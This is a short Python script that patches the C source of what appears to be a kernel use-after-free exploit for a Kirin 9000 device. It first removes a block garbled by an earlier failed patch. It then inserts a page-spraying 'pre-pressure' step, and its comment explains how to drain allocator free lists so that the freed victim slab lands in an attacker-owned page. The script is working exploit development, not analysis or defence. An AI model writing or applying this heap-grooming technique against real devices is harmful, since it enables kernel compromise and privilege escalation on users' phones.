import io, re, sys

p = r"E:\Kirin9000-43499\work\timer-98260\src\timer98260.c"
s = open(p, encoding='utf-8', newline='').read()

# 1) undo the literal backtick garbage introduced by the failed PowerShell patch
bad_start = s.find("        /* (2b) anon pressure:")
if bad_start >= 0:
    bad_end = s.find("        pn = g_prefill_n;", bad_start)
    assert bad_end > bad_start, "cannot locate end of bad block"
    s = s[:bad_start] + s[bad_end:]
    print("removed literal-backtick block")

# 2) insert the proper block (CRLF file)
anchor = "        pn = g_prefill_n;\r\n"
assert anchor in s, "anchor missing"
block = (
    "        /* (2b) anon pressure: the victim slab is about to be discarded into\r\n"
    "         * free_area[1][MOVABLE] -- this vendor's can_steal_fallback() never\r\n"
    "         * relabels the pageblock.  Drain the MOVABLE order-0 pool and the pcp\r\n"
    "         * *before* the discard so the post-discard faults have to descend into\r\n"
    "         * free_area[1][MOVABLE]; that list is LIFO, so its head is our freshly\r\n"
    "         * freed block and the fault that takes it hands us the UAF object\r\n"
    "         * inside a page we own. */\r\n"
    "        if (cfg->pre_pressure > 0) {\r\n"
    "            int b0 = g_spray_n;\r\n"
    "            spray_pages(cfg->target, cfg->pre_pressure);\r\n"
    "            logf_(\"round%d: pre-pressure anon pages=%d (total %d)\\n\", idx,\r\n"
    "                  g_spray_n - b0, g_spray_n);\r\n"
    "        }\r\n"
)
if "pre-pressure anon pages" not in s:
    s = s.replace(anchor, block + anchor, 1)
    print("inserted pre-pressure block")

open(p, 'w', encoding='utf-8', newline='').write(s)
print("ok")
